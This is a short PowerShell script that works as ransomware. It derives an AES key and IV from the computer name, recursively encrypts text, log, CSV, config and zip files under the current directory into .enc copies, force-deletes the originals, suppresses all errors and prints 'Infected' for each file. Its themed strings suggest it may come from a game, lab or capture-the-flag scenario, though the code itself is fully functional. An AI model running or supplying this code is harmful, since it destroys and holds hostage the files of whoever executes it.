$ErrorActionPreference = "SilentlyContinue"

$DefaultConfig = "SECTOR-00-NULL" 
$FallbackSeed  = "ABYSSAL_ECHO"

function Get-VoidKey {
    $TargetID = $env:COMPUTERNAME
    
    if ($null -eq $TargetID) { $TargetID = $DefaultConfig }

    $SeedString = "VALLEY_IV_WIDE_" + $TargetID 
    
    $RealSalt = [System.Text.Encoding]::UTF8.GetBytes("END_PROTOCOL_MASS")

    $Rfc = New-Object System.Security.Cryptography.Rfc2898DeriveBytes($SeedString, $RealSalt, 2500)
    
    return $Rfc.GetBytes(32), $Rfc.GetBytes(16)
}

function Invoke-VoidEncrypt {
    param ([string]$FilePath, [byte[]]$Key, [byte[]]$IV)
    try {
        $Bytes = [System.IO.File]::ReadAllBytes($FilePath)
        $Aes = New-Object System.Security.Cryptography.AesManaged
        $Aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
        $Aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
        $Aes.Key = $Key; $Aes.IV = $IV
        
        $Encryptor = $Aes.CreateEncryptor()
        $EncryptedBytes = $Encryptor.TransformFinalBlock($Bytes, 0, $Bytes.Length)
        [System.IO.File]::WriteAllBytes("$FilePath.enc", $EncryptedBytes)
        
        Write-Host "Infected: $FilePath"
    } catch {}
}

Write-Host "Initiating Sector-Wide Encryption..."

$Keys = Get-VoidKey
$Global:AesKey = $Keys[0]
$Global:AesIV  = $Keys[1]

$TargetFiles = Get-ChildItem -Path . -Recurse -Include *.txt, *.log, *.csv, *.cfg, *.zip -Name

foreach ($File in $TargetFiles) {
    if ($File -notlike "*aggelos.ps1*") {
        Invoke-VoidEncrypt -FilePath $File -Key $Global:AesKey -IV $Global:AesIV
        Remove-Item $File -Force
    }
}

Write-Host "Valley IV Silenced."